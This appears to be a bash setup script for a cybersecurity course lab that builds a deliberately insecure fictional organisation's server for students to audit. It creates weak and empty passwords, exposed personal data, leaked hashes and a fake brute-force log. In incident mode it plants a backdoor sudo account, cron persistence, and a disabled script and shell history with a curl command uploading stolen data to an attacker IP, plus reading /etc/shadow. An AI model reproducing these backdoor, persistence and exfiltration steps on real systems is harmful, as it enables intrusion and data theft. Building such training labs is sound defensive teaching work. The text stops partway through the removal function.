#!/usr/bin/env bash
# =============================================================================
#  orglab-setup.sh  -  Capstone lab server builder
#  PECB Cybersecurity Foundation, Sabah (7-17 December 2026)
#
#  Builds the server of one fictional organisation for the capstone
#  project "Secure Your Organisation".
#
#  Usage (as root, or with sudo on your own VM):
#    bash orglab-setup.sh ORG             build or reset the organisation's server
#    bash orglab-setup.sh ORG incident    build it with the Day 5 incident planted
#    bash orglab-setup.sh ORG remove      remove everything this script created
#
#  ORG is one of: homestay | clinic | coop | college | council
#
#  WARNING: this script makes a server INSECURE ON PURPOSE (weak and empty
#  passwords, open services, readable personal data). Run it ONLY on a
#  Killercoda playground or a dedicated, NAT-networked virtual machine.
#  It refuses to run on a physical machine.
#
#  Every organisation, person, MyKad number, password and record created here
#  is fictional. MyKad numbers use impossible dates (month 13-19) so they
#  cannot match a real person. IP addresses come from the documentation ranges
#  reserved by RFC 5737 (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).
# =============================================================================
set -euo pipefail

LAB_VERSION="1.2 (27 Nov 2026)"
LAB_TZ="Asia/Kuching"
LAB_DIR="/opt/orglab"
STATE_FILE="/etc/orglab.conf"

# ---------------------------------------------------------------- helpers ---
info() { printf '[orglab] %s\n' "$*"; }
warn() { printf '[orglab] WARNING: %s\n' "$*" >&2; }
die()  { printf '[orglab] ERROR: %s\n' "$*" >&2; exit 1; }

usage() {
  sed -n '9,16p' "$0" 2>/dev/null || true
  echo "ORG must be one of: homestay clinic coop college council"
  exit 1
}

epoch() { TZ="$LAB_TZ" date -d "$1" +%s; }
stamp() { TZ="$LAB_TZ" date -d "@$1" '+%b %e %H:%M:%S'; }
settime() { TZ="$LAB_TZ" touch -d "$2" "$1"; }   # settime FILE "2026-12-10 23:50:00"
has_systemd() { [ -d /run/systemd/system ]; }

# ----------------------------------------------------------------- checks ---
check_root() {  # shellcheck disable=SC2120
  [ "$(id -u)" -eq 0 ] || die "Run this as root. On your own VM, put sudo before bash, for example:
         curl -fsSL <setup link> | sudo bash -s -- ORG"
}

check_not_physical() {
  if command -v systemd-detect-virt >/dev/null 2>&1; then
    local v
    v="$(systemd-detect-virt 2>/dev/null || true)"
    if [ "$v" = "none" ] && [ "${ORGLAB_FORCE:-0}" != "1" ]; then
      die "This looks like a physical computer, not a virtual machine.
         This script makes a server insecure on purpose. Run it only on
         Killercoda or inside a dedicated virtual machine."
    fi
  else
    warn "Could not check whether this is a virtual machine. Continue only if it is."
  fi
}

check_os() {
  [ -r /etc/os-release ] || die "Cannot read /etc/os-release."
  local ID ID_LIKE PRETTY_NAME
  # Read only the fields we need, without overwriting this script's variables
  ID="$(. /etc/os-release; echo "${ID:-}")"
  ID_LIKE="$(. /etc/os-release; echo "${ID_LIKE:-}")"
  PRETTY_NAME="$(. /etc/os-release; echo "${PRETTY_NAME:-unknown}")"
  case "${ID:-}" in
    ubuntu|kali) : ;;
    *) case " ${ID_LIKE:-} " in
         *" debian "*|*" ubuntu "*) warn "Untested system (${PRETTY_NAME:-unknown}). Supported: Ubuntu LTS and Kali." ;;
         *) die "Unsupported system (${PRETTY_NAME:-unknown}). Use Ubuntu LTS or Kali Linux." ;;
       esac ;;
  esac
}

check_one_org() {
  if [ -f "$STATE_FILE" ]; then
    local existing
    existing="$(sed -n 's/^ORG=//p' "$STATE_FILE")"
    if [ -n "$existing" ] && [ "$existing" != "$ORG" ]; then
      die "This machine already holds the '$existing' server. Run: bash $0 $existing remove   first."
    fi
  fi
}

ensure_packages() {
  local missing=()
  command -v python3 >/dev/null 2>&1 || missing+=(python3)
  command -v openssl >/dev/null 2>&1 || missing+=(openssl)
  command -v cron    >/dev/null 2>&1 || [ -x /usr/sbin/cron ] || missing+=(cron)
  # ufw is needed for Day 8. Ubuntu ships it; Kali does not.
  command -v ufw     >/dev/null 2>&1 || [ -x /usr/sbin/ufw ]  || missing+=(ufw)
  if [ "${#missing[@]}" -gt 0 ]; then
    info "Installing: ${missing[*]}"
    if ! { apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq "${missing[@]}"; } >/dev/null 2>&1; then
      warn "Could not install ${missing[*]} (no internet?)."
    fi
  fi
  command -v python3 >/dev/null 2>&1 || die "python3 is required."
  command -v openssl >/dev/null 2>&1 || die "openssl is required."
}

# ------------------------------------------------------ organisation data ---
# STAFF entries: username|full name|role|sudo (yes/no)|password|in leaked file (yes/no)
# A password of EMPTY means the account has no password at all.
load_org() {
  case "$ORG" in
    homestay)
      ORG_NAME="Example Homestay & Tours"
      ORG_PLACE="Kundasang, Sabah"
      ORG_ABOUT="Family-run homestays and mountain tours. Takes online bookings from Malaysian and foreign guests."
      ATTACKER_IP="203.0.113.45"; NOISE_IP="198.51.100.23"; SCAN_IP="192.0.2.10"
      VICTIM="frontdesk"; DATA_MAIN="guests.csv"
      STAFF=(
        'owner|Owner|Owner and manager|yes|Kn8#rT2!vQ-homestay|yes'
        'frontdesk|Front Desk|Front desk and bookings|yes|sunshine|yes'
        'guide1|Tour Guide 1|Tour guide|no|123456|yes'
        'driver|Driver|Driver|no|qwerty|yes'
        'guide2|Tour Guide 2|Former tour guide (left June 2025)|no|letmein|yes'
        'intern|Intern (shared account)|Interns|no|EMPTY|no'
        'bkpsvc|Backup service|Service account|yes|password|yes'
      ) ;;
    clinic)
      ORG_NAME="Example Rural Clinic"
      ORG_PLACE="Keningau, Sabah"
      ORG_ABOUT="Private rural clinic with two doctors and five staff. Patient records are kept on one shared PC and this server."
      ATTACKER_IP="198.51.100.66"; NOISE_IP="203.0.113.7"; SCAN_IP="192.0.2.10"
      VICTIM="nurse1"; DATA_MAIN="patients.csv"
      STAFF=(
        'doctor|Doctor in Charge|Doctor in charge|yes|Ha7!pQz2-clinic|yes'
        'nurse1|Staff Nurse 1|Staff nurse|yes|iloveyou|yes'
        'pharmacy|Pharmacy Assistant|Pharmacy assistant|no|123456|yes'
        'reception|Reception (shared account)|Front counter, shared by 3 staff|no|letmein|yes'
        'nurse2|Staff Nurse 2|Former staff nurse (left March 2025)|no|password1|yes'
        'locum|Locum Doctor (shared account)|Visiting doctors|no|EMPTY|no'
        'bkpsvc|Backup service|Service account|yes|password|yes'
      ) ;;
    coop)
      ORG_NAME="Example Fishermen's Cooperative"
      ORG_PLACE="Semporna, Sabah"
      ORG_ABOUT="Fishermen's cooperative exporting seafood. Cold rooms are monitored by networked temperature sensors."
      ATTACKER_IP="192.0.2.150"; NOISE_IP="203.0.113.7"; SCAN_IP="198.51.100.23"
      VICTIM="treasurer"; DATA_MAIN="members.csv"
      STAFF=(
        'chairman|Chairman|Chairman|yes|Pb4%wLm9-coop|yes'
        'treasurer|Treasurer|Treasurer|yes|dragon|yes'
        'clerk1|Export Clerk|Export clerk|no|qwerty|yes'
        'sensor|Cold-room sensor gateway|Service account (IoT)|no|changeme|yes'
        'clerk2|Clerk 2|Former clerk (left January 2026)|no|123456|yes'
        'intern|Intern (shared account)|Interns|no|EMPTY|no'
        'bkpsvc|Backup service|Service account|yes|password|yes'
      ) ;;
    college)
      ORG_NAME="Example Private College"
      ORG_PLACE="Kota Kinabalu, Sabah"
      ORG_ABOUT="Private college with about 400 students. Runs its own online learning platform."
      ATTACKER_IP="203.0.113.99"; NOISE_IP="192.0.2.10"; SCAN_IP="198.51.100.23"
      VICTIM="lecturer1"; DATA_MAIN="students.csv"
      STAFF=(
        'registrar|Registrar|Registrar|yes|Lk9@vB3x-college|yes'
        'itofficer|IT Officer|IT officer|yes|secret|yes'
        'lecturer1|Lecturer 1|Lecturer|yes|monkey|yes'
        'lms|Learning platform|Service account|no|changeme|yes'
        'lecturer2|Lecturer 2|Former lecturer (left August 2025)|no|abc123|yes'
        'guest|Guest (shared account)|Visitors and students|no|EMPTY|no'
        'bkpsvc|Backup service|Service account|yes|password|yes'
      ) ;;
    council)
      ORG_NAME="Example District Council"
      ORG_PLACE="a fictional district, Sabah"
      ORG_ABOUT="District council (a public body). Runs a public services portal for licence applications and the council's social media."
      ATTACKER_IP="198.51.100.200"; NOISE_IP="203.0.113.7"; SCAN_IP="192.0.2.10"
      VICTIM="webadmin"; DATA_MAIN="residents.csv"
      STAFF=(
        'secretary|Council Secretary|Council secretary|yes|Bd2%nQ8r-council|yes'
        'webadmin|Web Administrator|Web administrator|yes|shadow|yes'
        'licensing|Licensing Clerk|Licensing clerk|no|123456|yes'
        'cctv|CCTV recorder|Service account (IoT)|no|changeme|yes'
        'clerk2|Clerk 2|Former clerk (left October 2025)|no|qwerty|yes'
        'kiosk|Public kiosk (shared account)|Front lobby kiosk|no|EMPTY|no'
        'bkpsvc|Backup service|Service account|yes|password|yes'
      ) ;;
    *) usage ;;
  esac
  HOST="${ORG}-srv"
  BASE="/srv/${ORG}"
  OWNER="${STAFF[0]%%|*}"
}

staff_field() { echo "$1" | cut -d'|' -f"$2"; }
is_staff() { local s; for s in "${STAFF[@]}"; do [ "${s%%|*}" = "$1" ] && return 0; done; return 1; }

# --------------------------------------------------------------- hostname ---
set_identity() {
  if ! grep -qE "[[:space:]]${HOST}([[:space:]]|$)" /etc/hosts; then
    echo "127.0.1.1 ${HOST} # orglab" >> /etc/hosts
  fi
  if has_systemd && command -v hostnamectl >/dev/null 2>&1; then
    hostnamectl set-hostname "$HOST" 2>/dev/null || warn "Could not set the hostname."
    hostnamectl set-hostname --pretty "$ORG_NAME" 2>/dev/null || true
    hostnamectl set-location "$ORG_PLACE" 2>/dev/null || true
    hostnamectl set-deployment production 2>/dev/null || true
  else
    hostname "$HOST" 2>/dev/null || warn "Could not set the hostname (container?)."
    echo "$HOST" > /etc/hostname 2>/dev/null || true
  fi
}

# ------------------------------------------------------------------ users ---
setup_users() {
  local s u name role sudo pw
  for s in "${STAFF[@]}"; do
    u="$(staff_field "$s" 1)"; name="$(staff_field "$s" 2)"; role="$(staff_field "$s" 3)"
    sudo="$(staff_field "$s" 4)"; pw="$(staff_field "$s" 5)"
    if ! id "$u" >/dev/null 2>&1; then
      useradd -m -s /bin/bash -c "$name ($role)" "$u"
    else
      usermod -c "$name ($role)" -s /bin/bash "$u"
    fi
    usermod -U "$u" >/dev/null 2>&1 || true
    if [ "$pw" = "EMPTY" ]; then
      passwd -d "$u" >/dev/null
    else
      echo "${u}:${pw}" | chpasswd
    fi
    chage -M 99999 -E -1 "$u"
    if [ "$sudo" = "yes" ]; then
      usermod -aG sudo "$u"
    else
      gpasswd -d "$u" sudo >/dev/null 2>&1 || true
    fi
  done
}

# ------------------------------------------------------------------- data ---
# Fictional MyKad-format numbers for staff: impossible month 13-19.
staff_mykad() {
  local i=$1
  printf '%02d%02d%02d-12-%04d' $(( (68 + i * 4) % 100 )) $(( 13 + i % 7 )) $(( 32 + i * 3 )) $(( 5011 + i * 137 ))
}

write_staff_csv() {
  local i=0 s
  {
    echo "username,full_name,role,mykad"
    for s in "${STAFF[@]}"; do
      echo "$(staff_field "$s" 1),$(staff_field "$s" 2),$(staff_field "$s" 3),$(staff_mykad $i)"
      i=$((i + 1))
    done
  } > "$BASE/data/staff.csv"
}

write_org_data() {
  case "$ORG" in
    homestay) cat > "$BASE/data/guests.csv" <<'EOF'
guest_name,id_number,nationality,email,check_in,nights,card_last4
Guest 001,851342-12-5123,Malaysian,guest001@example.com,2026-12-02,2,4417
Guest 002,921455-49-6034,Malaysian,guest002@example.com,2026-12-03,3,0291
Guest 003,P0000417 (DE),German,guest003@example.com,2026-12-04,4,7720
Guest 004,P0000932 (NL),Dutch,guest004@example.com,2026-12-04,4,3315
Guest 005,001538-12-5072,Malaysian,guest005@example.com,2026-12-05,1,8853
Guest 006,P0001208 (JP),Japanese,guest006@example.com,2026-12-06,2,1046
Guest 007,781633-47-6148,Malaysian,guest007@example.com,2026-12-06,2,5562
Guest 008,P0000655 (FR),French,guest008@example.com,2026-12-08,3,2209
Guest 009,951759-12-5391,Malaysian,guest009@example.com,2026-12-09,2,6670
Guest 010,031844-48-6286,Malaysian,guest010@example.com,2026-12-10,1,9184
EOF
    ;;
    clinic) cat > "$BASE/data/patients.csv" <<'EOF'
patient_name,mykad,visit_date,reason,attending
Patient 001,671349-12-5017,2026-12-01,Diabetes review,Doctor
Patient 002,881452-12-6094,2026-12-01,Antenatal check,Doctor
Patient 003,741535-48-5153,2026-12-02,Hypertension follow-up,Doctor
Patient 004,901638-12-6210,2026-12-02,Fever,Locum
Patient 005,821741-49-5277,2026-12-03,Wound dressing,Doctor
Patient 006,971844-12-6338,2026-12-04,Dengue screening,Locum
Patient 007,631947-47-6392,2026-12-04,Asthma review,Doctor
Patient 008,861350-12-6456,2026-12-05,Vaccination,Locum
Patient 009,931453-12-5511,2026-12-07,Back pain,Doctor
Patient 010,791556-48-6574,2026-12-08,Diabetes review,Doctor
EOF
    ;;
    coop)
      cat > "$BASE/data/members.csv" <<'EOF'
member_name,mykad,boat_registration,share_units,joined
Member 001,621339-12-5103,BOAT-0001,40,2009
Member 002,701442-12-5169,BOAT-0007,25,2011
Member 003,781545-49-5225,BOAT-0012,20,2014
Member 004,851648-12-6282,BOAT-0015,15,2016
Member 005,671751-47-5347,BOAT-0019,30,2010
Member 006,921854-12-6406,BOAT-0023,10,2019
Member 007,881957-48-5463,BOAT-0026,12,2018
Member 008,951360-12-5529,BOAT-0031,8,2021
EOF
      cat > "$BASE/data/invoices.csv" <<'EOF'
supplier,invoice_no,amount_rm,due_date,notes
Supplier A (ice),INV-2026-1187,4250.00,2026-12-15,Pay to account on file
Supplier B (cold-chain logistics),INV-2026-1204,12780.50,2026-12-18,Pay to account on file
Supplier C (packaging),INV-2026-1219,2310.00,2026-12-20,Pay to account on file
EOF
    ;;
    college) cat > "$BASE/data/students.csv" <<'EOF'
student_name,mykad,programme,semester,cgpa,email
Student 001,041341-12-5093,Diploma in IT,3,3.12,student001@example.com
Student 002,051444-48-6152,Diploma in IT,1,3.67,student002@example.com
Student 003,031547-12-5215,Diploma in Networking,5,2.88,student003@example.com
Student 004,041650-49-6276,Diploma in Business IT,3,3.45,student004@example.com
Student 005,021753-12-5331,Diploma in Networking,5,2.41,student005@example.com
Student 006,051856-47-6390,Diploma in IT,1,3.90,student006@example.com
Student 007,031959-12-5457,Diploma in Business IT,3,3.05,student007@example.com
Student 008,041362-12-6518,Diploma in Networking,3,3.21,student008@example.com
EOF
    ;;
    council) cat > "$BASE/data/residents.csv" <<'EOF'
applicant_name,mykad,village,application,status
Applicant 001,661337-12-5089,Village A,Business licence (sundry shop),Approved
Applicant 002,791440-12-6148,Village B,Hawker licence,Pending
Applicant 003,841543-48-5207,Village C,Signboard permit,Approved
Applicant 004,901646-12-6264,Village A,Business licence (tailor),Rejected
Applicant 005,731749-49-5321,Village B,Building renovation,Pending
Applicant 006,961852-12-6388,Village C,Hawker licence,Approved
EOF
    ;;
  esac
}

write_web() {
  mkdir -p "$BASE/web/admin"
  cat > "$BASE/web/index.html" <<EOF
<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>${ORG_NAME}</title></head>
<body>
<h1>${ORG_NAME}</h1>
<p>${ORG_PLACE}</p>
<h2>Staff login</h2>
<form method="post" action="/login">
  <label>Username <input name="username"></label>
  <label>Password <input name="password" type="password"></label>
  <button type="submit">Log in</button>
</form>
<h2>Enquiry form</h2>
<form method="post" action="/enquiry">
  <label>Full name <input name="full_name"></label>
  <label>IC No. <input name="ic_no"></label>
  <label>Email <input name="email"></label>
  <button type="submit">Send</button>
</form>
</body></html>
EOF
  cat > "$BASE/web/admin/index.html" <<EOF
<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Admin panel</title></head>
<body><h1>${ORG_NAME} - admin panel</h1>
<p>Temporary admin page set up by the previous IT contractor in 2023. No login required.</p>
<p><a href="/config.ini">Database settings</a></p>
</body></html>
EOF
  cat > "$BASE/web/config.ini" <<EOF
; ${ORG_NAME} web application settings
[database]
host = 127.0.0.1
name = ${ORG}_app
user = ${ORG}_app
password = ${ORG}DB2024!
EOF
}

write_readme() {
  cat > "$BASE/README.txt" <<EOF
${ORG_NAME}
${ORG_PLACE}

${ORG_ABOUT}

This server holds the organisation's records (data/), its website (web/)
and its logs (logs/). It was set up in 2023 by an IT contractor who has
since left. Nobody has reviewed its security since.

(Fictional organisation created for the PECB Cybersecurity Foundation
capstone, Sabah, December 2026. All people and records are invented.)
EOF
}

write_leaked() {
  local s u pw salt
  : > "$BASE/leaked/hashes.txt"
  for s in "${STAFF[@]}"; do
    u="$(staff_field "$s" 1)"; pw="$(staff_field "$s" 5)"
    [ "$(staff_field "$s" 6)" = "yes" ] || continue
    salt="$(printf '%s' "$u" | md5sum | cut -c1-8)"
    echo "${u}:$(openssl passwd -1 -salt "$salt" "$pw")" >> "$BASE/leaked/hashes.txt"
  done
  cat > "$BASE/leaked/NOTE.txt" <<EOF
Found on a paste site in November 2026: a copy of the password table from
the old ${ORG_NAME} booking/records system (retired 2024).
Several staff are believed to still use the same passwords.
EOF
}

# --------------------------------------------------------------- auth.log ---
# Events are written as "epoch|text" lines, sorted, then formatted as syslog.
EVENTS=""
ev() { EVENTS+="$1|$2"$'\n'; }

attempt() {  # attempt EPOCH USER IP PORT PID
  local t=$1 u=$2 ip=$3 port=$4 pid=$5
  if [ "$u" = "root" ] || is_staff "$u"; then
    ev "$t" "sshd[$pid]: Failed password for $u from $ip port $port ssh2"
  else
    ev "$t" "sshd[$pid]: Invalid user $u from $ip port $port"
    ev "$t" "sshd[$pid]: Failed password for invalid user $u from $ip port $port ssh2"
  fi
}

accepted() {  # accepted EPOCH USER IP PORT PID
  ev "$1" "sshd[$5]: Accepted password for $2 from $3 port $4 ssh2"
  ev "$1" "sshd[$5]: pam_unix(sshd:session): session opened for user $2(uid=$(id -u "$2" 2>/dev/null || echo 1000)) by (uid=0)"
}

build_base_events() {
  local t i u n
  local s2 s3
  s2="$(staff_field "${STAFF[1]}" 1)"; s3="$(staff_field "${STAFF[2]}" 1)"
  # Normal staff logins from the office network
  accepted "$(epoch '2026-12-04 08:52:10')" "$OWNER" 10.20.0.11 50122 2101
  accepted "$(epoch '2026-12-04 09:15:44')" "$s2"    10.20.0.12 50388 2140
  ev "$(epoch '2026-12-04 13:02:05')" "sshd[2233]: Failed password for $s3 from 10.20.0.13 port 51007 ssh2"
  accepted "$(epoch '2026-12-04 13:02:31')" "$s3"    10.20.0.13 51009 2234
  accepted "$(epoch '2026-12-05 08:47:52')" "$OWNER" 10.20.0.11 50631 2398
  accepted "$(epoch '2026-12-05 09:20:19')" "$s2"    10.20.0.12 50940 2412
  # A short probe on the evening of 5 December
  t=$(epoch '2026-12-05 22:15:03')
  for u in pi ubuntu admin pi ubuntu admin; do attempt "$t" "$u" "$SCAN_IP" $((47000 + t % 1000)) $((2500 + t % 97)); t=$((t + 41)); done
  # The main brute-force attack, early morning of 6 December
  local wordlist=(root admin test oracle "$VICTIM" guest support root postgres "$OWNER" admin ftp)
  n=${#wordlist[@]}
  t=$(epoch '2026-12-06 01:12:00')
  for i in $(seq 0 95); do
    attempt "$t" "${wordlist[$((i % n))]}" "$ATTACKER_IP" $((40000 + i * 7)) $((3001 + i))
    t=$((t + 37))
  done
  # A second, slower source later the same night
  t=$(epoch '2026-12-06 03:40:10')
  for i in $(seq 0 27); do
    if [ $((i % 2)) -eq 0 ]; then u=root; else u=admin; fi
    attempt "$t" "$u" "$NOISE_IP" $((55000 + i * 3)) $((3200 + i))
    t=$((t + 64))
  done
  accepted "$(epoch '2026-12-06 08:58:27')" "$OWNER" 10.20.0.11 51210 3401
  accepted "$(epoch '2026-12-07 08:44:03')" "$s2"    10.20.0.12 51533 3622
}

build_incident_events() {
  local t i vuid buid
  vuid="$(id -u "$VICTIM")"; buid="$(id -u sysupdate)"
  accepted "$(epoch '2026-12-10 08:41:12')" "$OWNER" 10.20.0.11 52011 4102
  # Targeted guessing of one account, then success
  t=$(epoch '2026-12-10 23:30:02')
  for i in $(seq 0 39); do
    ev "$t" "sshd[$((4300 + i))]: Failed password for $VICTIM from $ATTACKER_IP port $((41000 + i * 5)) ssh2"
    t=$((t + 25))
  done
  t=$(epoch '2026-12-10 23:47:12')
  ev "$t" "sshd[4351]: Accepted password for $VICTIM from $ATTACKER_IP port 41299 ssh2"
  ev "$t" "sshd[4351]: pam_unix(sshd:session): session opened for user $VICTIM(uid=$vuid) by (uid=0)"
  ev "$(epoch '2026-12-10 23:48:30')" "sudo:    $VICTIM : TTY=pts/1 ; PWD=/home/$VICTIM ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"
  ev "$(epoch '2026-12-10 23:49:03')" "sudo:    $VICTIM : TTY=pts/1 ; PWD=/home/$VICTIM ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash sysupdate"
  ev "$(epoch '2026-12-10 23:49:03')" "useradd[4412]: new user: name=sysupdate, UID=$buid, GID=$buid, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1"
  ev "$(epoch '2026-12-10 23:49:21')" "sudo:    $VICTIM : TTY=pts/1 ; PWD=/home/$VICTIM ; USER=root ; COMMAND=/usr/bin/passwd sysupdate"
  ev "$(epoch '2026-12-10 23:49:40')" "sudo:    $VICTIM : TTY=pts/1 ; PWD=/home/$VICTIM ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo sysupdate"
  ev "$(epoch '2026-12-10 23:49:40')" "usermod[4420]: add 'sysupdate' to group 'sudo'"
  ev "$(epoch '2026-12-10 23:50:12')" "sudo:    $VICTIM : TTY=pts/1 ; PWD=/home/$VICTIM ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sys-update"
  ev "$(epoch '2026-12-10 23:51:40')" "sudo:    $VICTIM : TTY=pts/1 ; PWD=/home/$VICTIM ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.cache/.d.tgz $BASE/data"
  t=$(epoch '2026-12-10 23:58:06')
  ev "$t" "sshd[4351]: Received disconnect from $ATTACKER_IP port 41299:11: disconnected by user"
  ev "$t" "sshd[4351]: pam_unix(sshd:session): session closed for user $VICTIM"
  accepted "$(epoch '2026-12-11 08:36:50')" "$OWNER" 10.20.0.11 52230 4630
}

write_authlog() {
  local line
  {
    printf '%s' "$EVENTS" | sed '/^$/d' | sort -t'|' -k1,1n -s | while IFS='|' read -r t text; do
      printf '%s %s %s\n' "$(stamp "$t")" "$HOST" "$text"
    done
  } > "$BASE/logs/auth.log"
}

# --------------------------------------------------------------- services ---
write_fake_service() {
  mkdir -p "$LAB_DIR/tls"
  cat > "$LAB_DIR/fake_service.py" <<'PYEOF'
#!/usr/bin/env python3
"""Lab-only fake services for the capstone. Deliberately insecure. Do not reuse."""
import functools, http.server, socketserver, ssl, sys


def banner(port, text):
    class Handler(socketserver.BaseRequestHandler):
        def handle(self):
            try:
                self.request.sendall((text.replace("\\n", "\r\n") + "\r\n").encode())
            except OSError:
                pass

    socketserver.ThreadingTCPServer.allow_reuse_address = True
    with socketserver.ThreadingTCPServer(("0.0.0.0", port), Handler) as server:
        server.serve_forever()


class Site(http.server.SimpleHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        self.rfile.read(length)
        body = b"<html><body><p>Thank you. Your request has been received.</p></body></html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def web(port, directory, cert=None, key=None):
    handler = functools.partial(Site, directory=directory)
    httpd = http.server.ThreadingHTTPServer(("0.0.0.0", port), handler)
    if cert:
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(cert, key)
        httpd.socket = context.wrap_socket(httpd.socket, server_side=True)
    httpd.serve_forever()


if __name__ == "__main__":
    mode = sys.argv[1]
    if mode == "banner":
        banner(int(sys.argv[2]), sys.argv[3])
    elif mode == "web":
        web(int(sys.argv[2]), sys.argv[3], *sys.argv[4:6])
PYEOF
  chmod 755 "$LAB_DIR/fake_service.py"
  if [ ! -f "$LAB_DIR/tls/${ORG}.crt" ]; then
    openssl req -x509 -newkey rsa:2048 -nodes -days 365 \
      -subj "/CN=${ORG}.example/O=${ORG_NAME}" \
      -keyout "$LAB_DIR/tls/${ORG}.key" -out "$LAB_DIR/tls/${ORG}.crt" >/dev/null 2>&1
    chmod 600 "$LAB_DIR/tls/${ORG}.key"
  fi
}

UNITS=(website-http website-https legacy-telnet legacy-ftp old-admin-panel)

write_unit() {  # write_unit NAME "Description" ARGS...
  local name=$1 desc=$2; shift 2
  cat > "/etc/systemd/system/${name}.service" <<EOF
[Unit]
Description=${desc}
After=network.target

[Service]
ExecStart=${PY} ${LAB_DIR}/fake_service.py $*
Restart=on-failure

[Install]
WantedBy=multi-user.target
EOF
}

setup_services() {
  write_fake_service
  if ! has_systemd; then
    warn "systemd is not running here, so the services were not created."
    return 0
  fi
  PY="$(command -v python3)"
  write_unit website-http   "${ORG_NAME} website (HTTP)"  web 80 "$BASE/web"
  write_unit website-https  "${ORG_NAME} website (HTTPS)" web 443 "$BASE/web" "$LAB_DIR/tls/${ORG}.crt" "$LAB_DIR/tls/${ORG}.key"
  write_unit legacy-telnet  "Legacy remote console (Telnet)" banner 23 "'${HOST} legacy remote console. Unauthorised access prohibited.\\nlogin:'"
  write_unit legacy-ftp     "Legacy file transfer (FTP)" banner 21 "'220 ${HOST} file transfer service ready'"
  write_unit old-admin-panel "Old admin panel" web 8080 "$BASE/web/admin"
  systemctl daemon-reload || warn "systemctl daemon-reload failed."
  local u
  for u in "${UNITS[@]}"; do
    systemctl enable "$u" >/dev/null 2>&1 || true
    systemctl restart "$u" >/dev/null 2>&1 || true
  done
  sleep 1
  for u in "${UNITS[@]}"; do
    systemctl is-active --quiet "$u" || warn "Service $u did not start (port already in use?)."
  done
}

setup_cron() {
  mkdir -p /etc/cron.d /var/backups
  cat > /etc/cron.d/nightly-backup <<EOF
# Nightly backup of ${ORG_NAME} records (set up 2023)
0 1 * * * root tar czf /var/backups/${ORG}-data.tgz ${BASE}/data >/dev/null 2>&1
EOF
  chmod 644 /etc/cron.d/nightly-backup
  if has_systemd; then systemctl enable --now cron >/dev/null 2>&1 || true; fi
}

# --------------------------------------------------------------- incident ---
clean_incident() {
  if id sysupdate >/dev/null 2>&1; then userdel -r sysupdate >/dev/null 2>&1 || userdel sysupdate || true; fi
  rm -f /etc/cron.d/sys-update /tmp/.sysupd.sh
  rm -rf /tmp/.cache/.d.tgz
  rmdir /tmp/.cache 2>/dev/null || true
  rm -f "/home/${VICTIM}/.bash_history"
}

plant_incident() {
  # Backdoor account
  useradd -m -s /bin/bash -c "System update service" sysupdate
  echo "sysupdate:$(openssl rand -base64 18)" | chpasswd
  usermod -aG sudo sysupdate
  settime /home/sysupdate "2026-12-10 23:49:03"

  # Persistence: a scheduled task (the script it runs is disabled)
  cat > /etc/cron.d/sys-update <<'EOF'
*/10 * * * * root /bin/bash /tmp/.sysupd.sh >/dev/null 2>&1
EOF
  chmod 644 /etc/cron.d/sys-update
  settime /etc/cron.d/sys-update "2026-12-10 23:50:12"

  cat > /tmp/.sysupd.sh <<EOF
#!/bin/bash
exit 0   # lab copy: disabled so it never runs
tar czf /tmp/.cache/.d.tgz ${BASE}/data
curl -s -T /tmp/.cache/.d.tgz http://${ATTACKER_IP}/upload/
EOF
  chmod 755 /tmp/.sysupd.sh
  settime /tmp/.sysupd.sh "2026-12-10 23:50:30"

  # Data staged for theft
  mkdir -p /tmp/.cache
  tar czf /tmp/.cache/.d.tgz -C / "${BASE#/}/data" 2>/dev/null
  settime /tmp/.cache/.d.tgz "2026-12-10 23:51:40"

  # What the attacker typed
  cat > "/home/${VICTIM}/.bash_history" <<EOF
whoami
id
sudo -l
sudo cat /etc/shadow
ls -la ${BASE}/data
sudo useradd -m -s /bin/bash sysupdate
sudo passwd sysupdate
sudo usermod -aG sudo sysupdate
echo '*/10 * * * * root /bin/bash /tmp/.sysupd.sh >/dev/null 2>&1' | sudo tee /etc/cron.d/sys-update
sudo tar czf /tmp/.cache/.d.tgz ${BASE}/data
curl -s -T /tmp/.cache/.d.tgz http://${ATTACKER_IP}/upload/
exit
EOF
  chown "${VICTIM}:${VICTIM}" "/home/${VICTIM}/.bash_history"
  chmod 600 "/home/${VICTIM}/.bash_history"
  settime "/home/${VICTIM}/.bash_history" "2026-12-10 23:58:06"
}

# ------------------------------------------------------------------ build ---
build() {
  info "Building the server for ${ORG_NAME} (${ORG}), version ${LAB_VERSION}"
  ensure_packages
  set_identity
  clean_incident
  setup_users
  mkdir -p "$BASE"/{data,logs,leaked,web}
  write_readme
  write_org_data
  write_staff_csv
  write_web
  write_leaked
  build_base_events
  if [ "$MODE" = "incident" ]; then
    plant_incident
    build_incident_events
  fi
  write_authlog

  # Permissions: some deliberately wrong
  chown -R root:root "$BASE"
  chmod 755 "$BASE" "$BASE/data" "$BASE/web" "$BASE/web/admin" "$BASE/leaked"
  chmod 750 "$BASE/logs"
  chmod 640 "$BASE"/data/*.csv "$BASE/logs/auth.log"
  chmod 644 "$BASE/data/$DATA_MAIN" "$BASE/web/config.ini" "$BASE/leaked/hashes.txt" \
            "$BASE/leaked/NOTE.txt" "$BASE/README.txt" "$BASE/web/index.html" "$BASE/web/admin/index.html"

  setup_services
  setup_cron
  printf 'ORG=%s\nVERSION=%s\nMODE=%s\n' "$ORG" "$LAB_VERSION" "$MODE" > "$STATE_FILE"

  echo
  info "Done. This is now the server of ${ORG_NAME}, ${ORG_PLACE}."
  if [ "$MODE" = "incident" ]; then
    info "Something happened on this server last night. Start with the logs in ${BASE}/logs."
  else
    info "Start with: hostnamectl, then explore ${BASE}"
  fi
  info "Remember: copy every command that works into your runbook."
}

remove_all() {
  info "Removing the ${ORG} lab from this machine"
  clean_incident
  local s u
  for s in "${STAFF[@]}"; do
    u="$(staff_field "$s" 1)"
